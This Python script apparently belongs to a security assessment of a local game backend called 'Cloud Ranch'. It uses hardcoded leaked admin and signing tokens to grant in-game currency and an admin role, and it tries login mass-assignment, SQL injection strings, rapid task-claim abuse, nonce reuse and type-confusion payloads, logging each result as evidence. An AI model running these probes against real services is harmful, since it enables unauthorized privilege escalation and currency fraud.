#!/usr/bin/env python3
"""Cloud Ranch misc probes: token-only admin grant, login mass-assignment/SQLi, task rate limit, nonce."""
import urllib.request, urllib.error, http.cookiejar, json, time

BASE = "http://127.0.0.1:8791"
LOG = open("evidence/14_misc_tests.log", "a")
ADMIN_TOKEN = "cr_admin_7d1e9b3a5c2f"
SIGN_KEY = "cr_live_sign_9f2c4b7e1a6d"

def log(line=""):
    print(line); LOG.write(line + "\n"); LOG.flush()

def make_opener():
    cj = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

op = make_opener()
anon_op = make_opener()

def call(method, path, body=None, label="", headers=None, opener=None, raw=None):
    data = raw if raw is not None else (json.dumps(body).encode() if body is not None else None)
    h = {"Content-Type": "application/json"} if data is not None else {}
    if headers: h.update(headers)
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=h)
    try:
        r = (opener or op).open(req); status, text = r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        status, text = e.code, e.read().decode()
    log(f"\n### {label}\n{method} {BASE}{path}")
    if headers: log("HEADERS: " + json.dumps(headers))
    if body is not None: log("PAYLOAD: " + json.dumps(body, ensure_ascii=False))
    if raw is not None: log("RAW: " + raw.decode(errors="replace"))
    log(f"STATUS: {status}\nRESPONSE: {text}")
    return status, text

log("=" * 70)
log(f"MISC PROBE RUN started_at={time.time()}")

# ---- 1. Token-only admin grant, NO session cookie, verify from a real session ----
st, t = call("POST", "/api/login", {"guest": True}, "login guest G1 (victim session)")
g1 = json.loads(t)["user"]
log("G1 user = " + g1)
call("GET", "/api/state", None, "G1 state before token-only grant")
call("POST", "/api/admin/grant", {"username": g1, "coins": 50000, "gems": 500},
     "M1 admin grant using ONLY leaked X-Admin-Token, NO cookie at all",
     headers={"X-Admin-Token": ADMIN_TOKEN}, opener=anon_op)
call("GET", "/api/state", None, "G1 state AFTER token-only grant (same session)")

st, t = call("POST", "/api/admin/grant", {"username": g1, "coins": 1, "gems": 1},
             "M2 negative control: X-Admin-Token = leaked SIGN_KEY (client JS secret) instead of admin token",
             headers={"X-Admin-Token": SIGN_KEY}, opener=anon_op)

# grant role escalation attempt
call("POST", "/api/admin/grant", {"username": g1, "coins": 0, "gems": 0, "role": "admin"},
     "M3 admin grant with extra role=admin field",
     headers={"X-Admin-Token": ADMIN_TOKEN}, opener=anon_op)
call("GET", "/api/state", None, "G1 state after M3 (did role change?)")

# ---- 2. Login mass-assignment / field injection ----
op2 = make_opener()
call("POST", "/api/login", {"guest": True, "role": "admin", "coins": 999999, "gems": 999, "level": 99},
     "M4 guest login with injected role/coins/gems/level fields", opener=op2)
call("GET", "/api/state", None, "state after M4", opener=op2)

# ---- 3. Login SQL injection attempts (negative controls) ----
op3 = make_opener()
call("POST", "/api/login", {"username": "admin", "password": "' OR '1'='1"},
     "M5a SQLi login admin / ' OR '1'='1", opener=op3)
call("POST", "/api/login", {"username": "admin' --", "password": "x"},
     "M5b SQLi login admin' --", opener=op3)
call("POST", "/api/login", {"username": "admin", "password": "wrong_password_123"},
     "M5c wrong password for admin (negative control)", opener=op3)

# ---- 4. Task-claim rate limit: 30 rapid claims ----
op4 = make_opener()
call("POST", "/api/login", {"guest": True}, "login guest for task-rate test", opener=op4)
t0 = time.time()
ok_count = 0; last_body = None
for i in range(30):
    ts = time.time() + i  # vary ts slightly
    req = urllib.request.Request(BASE + "/api/task/claim",
                                 data=json.dumps({"task": "daily_harvest", "ts": ts}).encode(),
                                 headers={"Content-Type": "application/json"}, method="POST")
    try:
        r = op4.open(req); code = r.status; body = r.read().decode()
    except urllib.error.HTTPError as e:
        code = e.code; body = e.read().decode()
    if code == 200: ok_count += 1
    last_body = (code, body)
log(f"\n### M6 30x rapid /api/task/claim in {time.time()-t0:.3f}s -> {ok_count}/30 returned 200; last={last_body}")
call("GET", "/api/state", None, "state after 30 task claims", opener=op4)

# ---- 5. Nonce analysis ----
st, t = call("GET", "/api/nonce", None, "M7a GET /api/nonce anonymous", opener=anon_op)
st, t = call("GET", "/api/nonce", None, "M7b GET /api/nonce anonymous again (unique?)", opener=anon_op)
st, t = call("GET", "/api/nonce", None, "M7c GET /api/nonce with guest session", opener=op4)
nonce = json.loads(t)["nonce"]
# use the same nonce twice in identical task claims
body = {"task": "daily_harvest", "ts": 1700000111, "nonce": nonce}
raw = json.dumps(body).encode()
call("POST", "/api/task/claim", None, "M7d task claim #1 WITH nonce from /api/nonce", opener=op4, raw=raw)
call("POST", "/api/task/claim", None, "M7e task claim #2 SAME nonce reused (nonce single-use?)", opener=op4, raw=raw)
call("POST", "/api/task/claim", {"task": "daily_harvest", "ts": 1700000222},
     "M7f task claim WITHOUT any nonce (is nonce required at all?)", opener=op4)

# ---- 6. Claim with amount as string / float? ----
call("POST", "/api/claim/batch", {"items": [{"kind": "coins", "amount": "1234567"}]},
     "M8 batch amount as JSON string '1234567'")
call("POST", "/api/claim/batch", {"items": [{"kind": "gems", "amount": 2.5}]},
     "M9 batch gems amount float 2.5")
call("GET", "/api/state", None, "state final (op4)", opener=op4)
log("\nDONE")
